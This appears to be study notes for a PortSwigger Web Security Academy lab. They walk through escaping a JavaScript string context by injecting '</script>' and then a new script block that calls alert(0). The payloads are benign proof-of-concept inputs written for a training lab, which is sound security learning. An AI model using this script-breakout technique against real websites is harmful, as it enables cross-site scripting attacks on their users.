---
title: "JavaScript String XSS: Escaped Quotes and Backslashes | PortSwigger"
description: >-
  XSS in a JavaScript String with Apostrophe and Backslash Escaped notes for
  PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and remediati
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# XSS in a JavaScript String with Apostrophe and Backslash Escaped

### Reflected XSS Into a JavaScript String with Single Quote and Backslash Escaped

Reflected XSS in the search terms tracking feature. The value reflected is inserted into a JavaScript string; Simple apostrophes and backslashes have escaped, making escape difficult.

Objective

* Get out of the escaped JavaScript string and call `alert()`.

<figure><img src="../../.gitbook/assets/{B4BF6BF3-E865-4CA6-93C3-77F303A56C58}.png" alt=""><figcaption></figcaption></figure>

Observations actuelles

* If `testing` is sent, the value is stored in the `searchTerm` variable of the script.
* Attempt to introduce a new variable:/ `testing'; var=test='thisIsATest`/ → It is observed that quotation marks and antislashes () are injected/present and prevent direct injection.

```bash
testing'; var=test='thisIsATest
```

* Simply inserting the script closure tag can close the script context: `</script>`

```javascript
</script>
```

<figure><img src="../../.gitbook/assets/{4896DDCD-7438-4CDB-8BCD-A2182B9B0377}.png" alt=""><figcaption></figcaption></figure>

* After closing, simple HTML text can be rendered: `</script><h1>HACK</h1>`

```javascript
</script><h1>HACK</h1>
```

<figure><img src="../../.gitbook/assets/{48AD1C5D-80B0-4D32-97C0-65A58F29B55B}.png" alt=""><figcaption></figcaption></figure>

* And finally, it is possible to run a `alert` by adding a new `<script>` after closing: `</script><script>alert(0)</script>`

```javascript
</script><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{C137BE47-B233-47C6-9F68-398E189107DF}.png" alt=""><figcaption></figcaption></figure>
